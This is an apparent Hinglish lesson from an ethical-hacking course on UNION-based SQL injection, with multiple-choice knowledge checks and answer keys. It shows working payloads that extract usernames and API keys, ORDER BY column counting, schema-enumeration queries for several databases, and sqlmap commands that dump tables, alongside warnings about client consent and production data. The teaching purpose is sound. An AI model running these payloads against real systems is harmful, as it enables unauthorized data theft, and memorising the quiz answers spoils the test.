## UNION SELECT: koi bhi table padho

`UNION` do queries ke results jodta hai. Agar vulnerable query apne results page pe dikhati hai,
to tum apna `SELECT` jod dete ho:

```sql
SELECT name, price FROM products WHERE name LIKE '%x' UNION SELECT username, api_key FROM users-- %'
```

Do rules:

1. Dono taraf **columns ki ginti same** honi chahiye.
2. Column types compatible hone chahiye (jahan page strings print karta hai wahan strings).

Pehle column count nikaalo:

```text
' ORDER BY 1--      chalta hai
' ORDER BY 2--      chalta hai
' ORDER BY 3--      error  -> query mein 2 columns hain
' UNION SELECT NULL,NULL--   ginne ke liye ye bhi chalta hai
```

```knowledge-check
{"questions": [{"id": "whh-union-cols-q1", "type": "mcq", "prompt": "' ORDER BY 4-- chalta hai par ' ORDER BY 5-- error deta hai. Tumhare UNION SELECT mein kitne columns hone chahiye?", "options": [{"id": "a", "text": "3"}, {"id": "b", "text": "4"}, {"id": "c", "text": "5"}, {"id": "d", "text": "Kitne bhi"}], "correct": "b", "explanation": "Column 5 se order karna fail hota hai kyunki wo exist nahi karta. Query 4 columns lautati hai, to UNION ko 4 chahiye."}]}
```

## Database ka naksha banao

UNION chal jaaye to database se uske baare mein hi poocho:

| Database | Tables ki list | Version |
|----------|-------------|---------|
| MySQL / MariaDB | `SELECT table_name FROM information_schema.tables` | `@@version` |
| PostgreSQL | `information_schema.tables` | `version()` |
| SQL Server | `information_schema.tables`, `sys.tables` | `@@version` |
| SQLite | `SELECT name FROM sqlite_master WHERE type='table'` | `sqlite_version()` |
| Oracle | `SELECT table_name FROM all_tables` (har jagah `FROM dual` chahiye) | `v$version` |

Phir columns (`information_schema.columns WHERE table_name='users'`, ya `sqlite_master` ka `sql`
column), phir data.

```knowledge-check
{"questions": [{"id": "whh-union-schema-q1", "type": "mcq", "prompt": "SQLite app pe tumhare paas UNION injection hai. Kaunsi query tables list karti hai?", "options": [{"id": "a", "text": "SELECT table_name FROM all_tables"}, {"id": "b", "text": "SELECT name FROM sqlite_master WHERE type='table'"}, {"id": "c", "text": "SHOW TABLES"}, {"id": "d", "text": "SELECT * FROM sys.tables"}], "correct": "b", "explanation": "SQLite apna schema sqlite_master mein rakhta hai. all_tables Oracle hai, sys.tables SQL Server, SHOW TABLES MySQL statement hai jo UNION mein use nahi hota."}]}
```

## sqlmap: automation, dhyaan se

sqlmap SQL injection ko automatically detect aur exploit karta hai:

```bash
sqlmap -u "http://10.10.0.7/search?q=chai" --batch            # q parameter test karo
sqlmap -u "http://10.10.0.7/search?q=chai" --batch --dbs      # databases list karo
sqlmap -u "..." --batch -D shop -T users --dump               # ek table dump karo
sqlmap -u "http://10.10.0.7/login" --data "username=a&password=b" --batch
sqlmap -r request.txt --batch                                  # Burp se save ki hui request
```

Professional saavdhaaniyaan:

- Production pe `--dump` asli personal data tumhare laptop pe copy kar deta hai. Sirf zaroorat
  jitna dump karo, ya `--count` aur column names se saabit karo.
- `--risk 3` aur `--level 5` aise payloads bhejte hain jo data badal sakte hain (`UPDATE` mein
  `OR`). Jab tak client ne haan na kaha ho, defaults rakho.
- Pehle manual technique samjho; interviews aur OSCP-style exams check karte hain ki tum haath se
  kar sakte ho.

```knowledge-check
{"questions": [{"id": "whh-union-sqlmap-q1", "type": "mcq", "prompt": "Production app pe sqlmap --risk 3 khatarnaak kyun hai?", "options": [{"id": "a", "text": "Ye slow hai"}, {"id": "b", "text": "Ye OR-based payloads jodta hai jo UPDATE/DELETE statements tak pahunch ke bahut saari rows badal ya mita sakte hain"}, {"id": "c", "text": "Ye --batch band kar deta hai"}, {"id": "d", "text": "Ye sirf Oracle pe chalta hai"}], "correct": "b", "explanation": "UPDATE ke WHERE clause mein pahunchne wala OR 1=1 har row update kar deta hai. Higher risk levels yahi payloads use karte hain."}]}
```
